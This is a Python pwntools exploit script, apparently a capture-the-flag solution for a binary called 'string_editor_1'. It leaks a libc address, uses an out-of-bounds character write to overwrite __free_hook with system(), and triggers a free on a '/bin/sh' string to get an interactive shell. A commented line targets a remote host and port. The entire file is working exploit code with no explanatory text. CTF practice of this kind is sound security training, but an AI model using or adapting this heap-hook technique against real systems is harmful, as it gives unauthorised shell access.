#!/usr/bin/env python3

from pwn import *

elf = ELF("./string_editor_1")
libc = ELF("./libc.so.6")

conn = elf.process()
#conn = remote("143.244.152.111", 42005)

conn.recvuntil("0x")
leak = int(conn.recvline(), 16)
libc.address = leak-libc.symbols["system"]

log.info("system(): " + hex(leak))
log.info("__free_hook: " + hex(libc.symbols["__free_hook"]))

def write(i, val):
  conn.sendlineafter("What character would you like to edit? (enter in 15 to get a fresh pallette)\n", str(i))
  conn.sendlineafter("What character should be in that index?\n", chr(val))

log.info("Writing '/bin/sh\\x00' to our string")
for index, letter in enumerate("/bin/sh\x00"):
  write(index, ord(letter))

conn.recvuntil("DEBUG: ")
chunk_addr = int(conn.recvline(), 0) - 7
log.info("Chunk address: " + hex(chunk_addr))

offset = libc.symbols["__free_hook"] - chunk_addr

system_list = []
for n in range(8):
  system_list.append((libc.symbols["system"] >> (n*8)) % 256)

log.info("Bytes to write to __free_hook: " + str([hex(_) for _ in system_list]))

for index, b in enumerate(system_list):
  write(offset+index, b)

conn.sendlineafter("What character would you like to edit? (enter in 15 to get a fresh pallette)\n", "15")

conn.interactive()
